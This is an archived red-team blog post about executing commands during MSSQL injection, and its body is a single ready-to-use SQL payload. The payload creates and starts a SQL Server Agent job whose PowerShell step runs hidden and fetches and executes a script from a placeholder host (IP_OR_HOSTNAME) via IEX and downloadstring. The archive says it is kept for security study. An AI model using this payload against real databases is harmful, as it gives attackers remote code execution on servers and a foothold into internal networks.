---
title: MSSQL注入时通过Agent Job执行命令
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Mssql_Agent_Job_Exec.html
published_at: '2016-10-09'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 1USE msdb; EXEC dbo.sp_add_job @job_name = N'test_powershell_job1' ; EXEC sp_add_jobstep @job_name = N'test_powershell_job1',
  @step_name = N'test_powershell_nam...
license: 版权归原作者所有
content_hash: sha256:f91a182fec51758089e0933d77134beb0d79cba4addb6eaca9f8d3386d0dae9c
---

> **原文标题**：MSSQL注入时通过Agent Job执行命令
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Mssql_Agent_Job_Exec.html>
> **发布日期**：2016-10-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

```nginx
USE msdb; EXEC dbo.sp_add_job @job_name = N'test_powershell_job1' ; EXEC sp_add_jobstep @job_name = N'test_powershell_job1', @step_name = N'test_powershell_name1', @subsystem = N'PowerShell', @command = N'powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring(''http://IP_OR_HOSTNAME/file''))"', @retry_attempts = 1, @retry_interval = 5 ;EXEC dbo.sp_add_jobserver @job_name = N'test_powershell_job1'; EXEC dbo.sp_start_job N'test_powershell_job1';
```
